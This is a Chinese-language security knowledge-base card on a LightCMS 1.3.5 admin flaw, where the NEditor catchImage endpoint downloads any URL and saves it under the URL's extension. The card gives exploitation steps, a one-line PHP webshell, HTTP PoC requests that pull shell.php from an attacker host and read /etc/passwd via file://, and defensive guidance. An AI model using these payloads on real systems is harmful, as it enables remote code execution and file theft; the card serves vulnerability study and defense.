---
id: web-generic-file-upload-lightcms-neditor-catchimage-remote-download-extension-webshell
title: LightCMS 1.3.5 后台 NEditor catchImage 远程抓取并按 URL 后缀落盘：file:// 任意文件读取与写 PHP 木马 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: lightcms-neditor-catchimage-file-get-contents-extension-write
tags:
- lightcms
- php
- laravel
- neditor
- catchimage
- file-upload
- arbitrary-file-write
- ssrf
- file-read
- webshell
cve: []
severity: high
confidence: high
status: verified
affected_versions: LightCMS 1.3.5（原文版本；1.3.7 修复为 curl 抓取 + Image 解析 + 后缀白名单）
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V912
  verified_at: '2026-11-17T16:37:38+08:00'
  notes: 9 张图全部读取并与原文核对：图01 为 1.3.5 catchImage 源码（file_get_contents()、extension 取自 parse_url path、Storage::disk put），与卡片伪代码/PoC 一致；图02-04 为 1.3.7 patch（fetchImageFile+curl+Image::make+isAllowedImageType），卡片'1.3.7 修复为 curl 抓取+Image 解析+后缀白名单'表述与图一致；图05-06 为 AbstractDecoder::init 与 initFromUrl 的 file_get_contents（属于 1.3.7 phar 场景，已由既有卡覆盖，未重复建卡）；图07 后台封面上传、图08 Burp catchImage 请求、图09 反弹 shell www-data 均与原文一致。与既有卡 web-php-deserialization-lightcms-catchimage-phar-url-in-url-rce（1.3.7 phar/URL 套 URL 链）版本与机制不同，两卡不重复；affected_versions 1.3.5（1.3.7 修复）标注准确。未实测复现；dup-scan 无涉及本篇 pair。
url: /docs/web/generic/file-upload/web-generic-file-upload-lightcms-neditor-catchimage-remote-download-extension-webshell/
draft: false
kb_aliases:
- LightCMS catchImage
- LightCMS 1.3.5 RCE
- 后台远程下载写马
- 后缀取自 URL 的远程文件写入
- file_get_contents 任意协议读取
---

## 一句话结论

LightCMS 1.3.5 后台 NEditor 的 `catchImage` 对用户提交的 URL 直接 `file_get_contents` 并按"URL 路径中的后缀"决定落盘文件名——`file://` 可读任意文件（SSRF/任意文件读取），而把一句话木马托管在攻击者服务器、以 `http://.../shell.php` 提交，服务器会把内容以 `.php` 后缀保存进 Web 可访问的 `upload/image/` 目录，访问返回的 URL 即可 getshell；1.3.7 才改为 curl 抓取 + Image 解析 + 后缀白名单。

## 原理

- **接口源码逻辑**：`app/Http/Controllers/Admin/NEditorController.php` 的 `catchImage` 取 POST 的 `file[]` 数组，对每个 URL 执行：
  - `$extension = pathinfo(parse_url($v, PHP_URL_PATH), PATHINFO_EXTENSION);` —— 扩展名取自 URL 的 path 部分，完全由攻击者控制；
  - `$path = date('Ym').'/'.md5($v).'.'.($extension == '' ? 'jpg' : $extension);`
  - `Storage::disk(...)->put($path, file_get_contents($v));`
  即：文件名可控、扩展名可控、内容来自 `file_get_contents($url)`。
- **任意协议读取**：`file_get_contents` 支持 PHP 已注册的流包装器，`file:///etc/passwd`、`php://filter` 等均可读取（`allow_url_fopen` 开启时 http/https 也可）；把读取结果保存到 upload 目录并返回 URL，等于把任意文件复制到可下载位置，既是 SSRF 也是任意文件读取。
- **写 PHP 木马**：攻击者在自己服务器放 `shell.php`（内容为一句话），向接口提交其 http URL；`parse_url(...PHP_URL_PATH)` 得到 `shell.php`，扩展名 `php`，`file_get_contents` 下载内容后以 `.php` 后缀写入 `upload/image/<Ym>/<md5(url)>.php`。Laravel 的 `public/upload` 目录默认可直接访问且 PHP 会解析 `.php`，访问接口响应返回的 url 即执行木马。
- **为什么是"远程下载写马"而非普通上传**：服务端不校验内容类型、不限制协议、不限制扩展名，等价于一个"把任意 URL 内容按任意后缀写到 Web 目录"的写入原语；攻击者不需绕过上传表单的任何白名单。
- **修复与残留**：1.3.7 的 patch 新增 `fetchImageFile()`，用 curl 抓取、`Image::make($data)` 解析图片并用 `isAllowedImageType()` 过滤后缀，堵住了直接写 PHP；但 `Image::make` 对 `phar://` 的流包装器处理又引入 phar 反序列化触发点（见关联卡）。

## 触发条件

- 目标为 LightCMS 1.3.5（受影响版本），已获得后台管理员会话（`/admin/neditor/serve/catchImage` 路由在后台）。
- `allow_url_fopen` 开启，`file_get_contents` 可访问 http:// 与外网；`file://` 读取仅需文件可读权限。
- `upload` 目录位于 Web 根下可访问、未被禁止 PHP 解析（默认部署即满足）。

## 利用步骤

1. 在攻击者服务器放置 `shell.php`，内容 `<?php eval($_POST[1]);?>`（或任意 webshell）。
2. 登录后台拿到会话，向 `POST /admin/neditor/serve/catchImage` 提交 `file[]=http://attacker/shell.php`。
3. 服务器 `file_get_contents` 下载该内容，按 URL 后缀 `.php` 保存到 `upload/image/<Ym>/<md5(url)>.php`，响应中返回 `url`。
4. 访问返回的 URL，用 `1=system('id')` 验证命令执行，getshell。
5. 任意文件读取变体：提交 `file[]=file:///etc/passwd`（无后缀时默认存为 `.jpg`），再访问返回 URL 取内容；也可读取源码/配置/密钥。

## PoC

```http
POST /admin/neditor/serve/catchImage HTTP/1.1
Host: target.example
Cookie: lightcms_session=<admin-session>
Content-Type: application/x-www-form-urlencoded
Content-Length: 46

file[]=http://attacker.example/shell.php
```

```http
POST /admin/neditor/serve/catchImage HTTP/1.1
Host: target.example
Cookie: lightcms_session=<admin-session>
Content-Type: application/x-www-form-urlencoded

file[]=file:///etc/passwd
```

```text
# 响应返回 {"list":[{"url":"http://target.example/upload/image/202102/<md5>.php","source":"http://attacker.example/shell.php","state":"SUCCESS"}]}
# 访问该 url 并 POST 1=system('id') 即执行；file:// 变体同样通过返回 url 读取内容
```

## 变体与关联

- 与 [[web-php-deserialization-lightcms-catchimage-phar-url-in-url-rce]]：同一功能在 1.3.7 的修复绕过（curl 抓取响应体被当作图片 URL，`Image::make` 经 `initFromUrl` 的 `file_get_contents` 触发 phar 反序列化），是本卡"直接写马"被堵后的下一代利用方式。
- 与 [[web-php-file-inclusion-lightcms-neditor-catchimage-testinclude-rce]]：同为 LightCMS 后台 NEditor 生态的另一条 getshell 链（catchimage 文件读取 + testInclude 包含图片马），组件相同但机制不同。
- 与 [[web-generic-file-upload-ueditor-net-catchimage-source-remote-write-aspx]]、[[web-generic-file-upload-phpcms9-member-register-editor-remote-copy-php]] 同属"编辑器远程抓取功能按攻击者后缀落盘写脚本"模式，UEditor/NEditor 系列编辑器的 catchimage 是常见入口。

## 检测与防御

- 远程抓取功能仅允许 http/https 且做 SSRF 防护（拒绝内网/回环/file:// 等协议），保存路径的扩展名由服务端按 MIME/图像解析结果决定，不取 URL 后缀。
- 上传目录禁止 PHP 解析（Nginx `location ~ \.php$` 不匹配 upload 目录，或独立域名/CDN 存储）；`allow_url_fopen` 按需关闭，`file_get_contents` 不用于不可信 URL。
- 审查后台编辑器的 catchimage/远程抓取接口，限制可访问域名白名单，抓取内容重编码为图片后再落盘（LightCMS 1.3.7 的 `Image::make` 思路，但需注意 phar 协议）。
- 监控 upload 目录新增 `.php` 文件与后台 catchimage 请求中的 `file=` 参数（含 `file://`、内网地址、非常规后缀）。
- 升级到修复版本后仍需关注后续绕过（phar 链），并定期审计第三方编辑器组件。
